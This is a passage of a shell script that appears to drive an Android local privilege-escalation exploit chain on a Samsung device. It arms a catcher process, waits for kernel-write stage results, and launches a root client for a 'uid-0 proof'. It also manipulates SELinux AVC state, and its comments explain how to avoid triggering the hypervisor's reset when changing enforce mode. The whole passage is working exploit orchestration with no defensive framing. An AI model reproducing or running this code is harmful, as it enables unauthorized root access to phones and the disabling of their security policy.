echo "[gl] arming t=$(STAMP) catcher_pid=${CPID:-unknown} stage_a=${SA:-unknown} stage_b=${SB:-unknown} face=$GL_ARM_FAIL sync_pid=$SYNC_LOOP"
# Handoff evidence for the arm file: the namespaces of the two sides, and
# whether each side can see the path the gate polls.  A gate that polls its
# whole window with open_errno=2 either cannot see this path or polls before
# it exists, and these three lines tell the two apart.
echo "[gl] arm-ns runner_mnt=$(readlink /proc/$$/ns/mnt 2>/dev/null) catcher_mnt=$(readlink /proc/${CPID:-0}/ns/mnt 2>/dev/null) runner_pid=$(readlink /proc/$$/ns/pid 2>/dev/null) catcher_pidns=$(readlink /proc/${CPID:-0}/ns/pid 2>/dev/null)"
echo "[gl] arm-path file=$(ls -l "$ARM" 2>&1 | tr -s ' ') seen_by_runner=$([ -f "$ARM" ] && echo 1 || echo 0) seen_by_catcher=$([ -f "/proc/${CPID:-0}/root${ARM}" ] && echo 1 || echo 0)"
echo "[gl] arm-selinuxfs runner=$(grep -c selinuxfs /proc/$$/mountinfo 2>/dev/null) catcher=$(grep -c selinuxfs /proc/${CPID:-0}/mountinfo 2>/dev/null)"
case "$GL_ARM_FAIL" in
  refuse)
    ( umask 077; printf %s "DRY-RUN-REFUSED-NONCE" > "$ARM.stage"; chmod 600 "$ARM.stage"; mv "$ARM.stage" "$ARM" )
    echo "[gl] arm-file-refused-on-purpose t=$(STAMP) bytes=$(wc -c < "$ARM" 2>/dev/null)"
    ;;
  timeout)
    echo "[gl] arm-file-not-created t=$(STAMP) expect=arm_timeout wait_ms=$GL_ARM_WAIT_MS"
    ;;
  *)
    # Context pre-cache already ran above, before stage-a started.
    ( umask 077; printf %s "$ARM_NONCE" > "$ARM.stage"; chmod 600 "$ARM.stage"; mv "$ARM.stage" "$ARM" )
    # Durable capture: the arm file is removed at teardown so a stale arm can
    # never arm a later run.  Copy its bytes and hash to a path the teardown
    # does not touch, so the record is an artifact and not a description.
    cp -f "$ARM" "$R/arm.copy" 2>/dev/null
    md5sum "$ARM" > "$R/arm.md5" 2>/dev/null
    echo "[gl] arm-capture t=$(STAMP) path=$ARM copy=$R/arm.copy md5=$(cut -d' ' -f1 "$R/arm.md5" 2>/dev/null) bytes=$(wc -c < "$ARM" 2>/dev/null)"
    echo "[gl] arm-boot t=$(STAMP) boot_id=$(cat /proc/sys/kernel/random/boot_id) uptime=$(cut -d' ' -f1 /proc/uptime)"
    echo "[gl] arm-file-written t=$(STAMP) bytes=$(wc -c < "$ARM" 2>/dev/null)"
    ;;
esac
RESULT=; ABORT=
SYNC_STARTED=0
for i in $(seq 1 240); do
  if [ "$SYNC_STARTED" = 0 ] && [ "${GL_SYNC:-0}" = 1 ] &&
     grep -aq "gate-open" catcher.log 2>/dev/null; then
    rm -f "$R/.sync.stop"
    ( while [ ! -f "$R/.sync.stop" ]; do sync; sleep 1; done ) &
    SYNC_LOOP=$!
    SYNC_STARTED=1
    echo "[gl] sync-start t=$(STAMP) pid=$SYNC_LOOP after=gate-open"
  fi
  RESULT=$(grep -a "stage-a59-result pid=" catcher.log 2>/dev/null | tail -n1)
  [ -n "$RESULT" ] && break
  ABORT=$(grep -a "stage-fops-write-root-arm-abort" catcher.log 2>/dev/null | tail -n1)
  [ -n "$ABORT" ] && break
  [ $((i % 3)) -eq 0 ] && sample "$CPID" catcher
  sleep 1
done
echo "[gl] wait-done t=$(STAMP) result=${RESULT:-none} abort=${ABORT:-none}"
echo "[gl] arm-trace:"
grep -aE "arm-poll|arm-heartbeat|arm-abort|gate-open|chain1-armed|stage-fops-write-root-signal|stage-fops-write-root-result" catcher.log 2>/dev/null | tail -n 14
if [ -f "$R/r5-avc-node-flip.boot" ] || grep -aq "stage-selinux-avc-node .*write=4" catcher.log 2>/dev/null; then
  EFF_MSG=$(sh -c 'printf x > /sys/fs/selinux/create' 2>&1)
  EFF_RC=$?
  echo "[gl] r5-effective-probe t=$(STAMP) path=/sys/fs/selinux/create rc=$EFF_RC msg=${EFF_MSG:-none} expect_msg='Invalid argument'"
fi
SERVICE_PID=$(echo "$RESULT" | sed -n "s/.*service_pid=\([0-9]*\).*/\1/p")
if [ -z "$SERVICE_PID" ] || [ "$SERVICE_PID" = 0 ]; then
  echo "error: no service pid t=$(STAMP)"
  echo "[gl] teardown: sample before release"
  sample "$CPID" catcher; sample "${SA:-0}" stage-a; sample "${SB:-0}" stage-b
  for p in $SA $SB; do kill -TERM $p 2>/dev/null; done
  sleep 2
  for p in $SA $SB; do kill -KILL $p 2>/dev/null; done
  HPID=$(ps -A -o PID,PPID,NAME 2>/dev/null | awk '$2==1 && $3 ~ /toybox/ {print $1; exit}')
  if [ -n "$HPID" ]; then kill -TERM $HPID 2>/dev/null; sleep 1; kill -KILL $HPID 2>/dev/null; fi
  echo "[gl] teardown-done t=$(STAMP) killed_stages=${SA:-none}/${SB:-none} holder=${HPID:-none} uptime=$(cut -d' ' -f1 /proc/uptime) boot_id=$BOOT_ID"
  grep -a "fops_readback" catcher.log 2>/dev/null | tail -n 2
  touch "$R/.sync.stop"
  exit 3
fi
# R5 / enforce-write guard (2026-12-16, decision note
# rootmgr/evidence/phantom/selinux-achievable-end-state-20261216.txt).
# After the R5 AVC-node flip, no write to /sys/fs/selinux/enforce may run:
# with the node's permissive flag set, an allowed enforce write enters
# enforcing_set() -> uh_call(UH_APP_RKP, RKP_KDP_X60, ...) and resets the
# phone.  avc_client.sh makes that write, so phase 4 keeps the uid-0 proof
# and skips avc_client.sh when R5 was requested (GL_SELINUX_AVC_NODE, any
# non-empty value enables it in the payload), when catcher.log shows the R5
# store (write=4), or when a flip was already recorded in this boot.
R5_GUARD=0
R5_GUARD_WHY=none
R5_MARK="$R/r5-avc-node-flip.boot"
if [ -n "${GL_SELINUX_AVC_NODE:-}" ]; then
  R5_GUARD=1
  R5_GUARD_WHY=selinux_avc_node_env
fi
if grep -aq "stage-selinux-avc-node .*write=4" catcher.log 2>/dev/null; then
  R5_GUARD=1
  R5_GUARD_WHY=avc_node_flip_log
  printf '%s\n' "$BOOT_ID" > "$R5_MARK" 2>/dev/null || true
fi
if [ "$R5_GUARD" = 0 ] && [ -f "$R5_MARK" ] &&
   [ "$(cat "$R5_MARK" 2>/dev/null)" = "$BOOT_ID" ]; then
  R5_GUARD=1
  R5_GUARD_WHY=avc_node_flip_same_boot
fi
echo "[gl] r5-enforce-guard=$R5_GUARD why=$R5_GUARD_WHY t=$(STAMP)"
printf "IONSTACK_A55_ABSTRACT_NAME=%s\nIONSTACK_A55_AUTH_NONCE=%s\nIONSTACK_A55_EXPECT_SERVICE_PID=%s\n" "$SVC" "$NONCE" "$SERVICE_PID" > service.g49.env
chmod 600 service.g49.env
echo "[gl] phase 4: uid-0 proof (service pid=$SERVICE_PID) t=$(STAMP)"
rm -f "$R/avc-request" "$R/avc-done" "$R/avc-final" "$R/avc-client.log" "$R/selinux-avc.log"
IONSTACK_A55_ABSTRACT_NAME=$SVC IONSTACK_A55_AUTH_NONCE=$NONCE IONSTACK_A55_EXPECT_SERVICE_PID=$SERVICE_PID ./a55_root_client --proof
if [ "$R5_GUARD" = 1 ]; then
  echo "[gl] avc-client skipped r5_guard=1 why=$R5_GUARD_WHY enforce_write=none t=$(STAMP)"
else
  echo "[gl] avc-client start t=$(STAMP)"
  IONSTACK_A55_ABSTRACT_NAME=$SVC IONSTACK_A55_AUTH_NONCE=$NONCE IONSTACK_A55_EXPECT_SERVICE_PID=$SERVICE_PID ./a55_root_client -c "sh /data/local/tmp/gl/avc_client.sh"
  echo "[gl] avc-client rc=$? t=$(STAMP)"
  for i in $(seq 1 180); do [ -f "$R/avc-final" ] && break; sleep 1; done
  echo "[gl] avc-relay-log:"
  cat "$R/selinux-avc.log" 2>/dev/null
  echo "[gl] avc-client-log:"
  cat "$R/avc-client.log" 2>/dev/null
  echo "[gl] avc-done: $(cat "$R/avc-done" 2>/dev/null)"
  echo "[gl] avc-final: $(cat "$R/avc-final" 2>/dev/null)"
fi
echo "[gl] enforce=$(getenforce) boot=$(getprop ro.boot.bootreason)"
echo "[gl] gate-crumbs:"
cat "$R/selinux-crumb.log" 2>/dev/null
touch "$R/.sync.stop"
echo "[gl] done t=$(STAMP) uptime=$(cut -d' ' -f1 /proc/uptime) boot_id=$BOOT_ID"
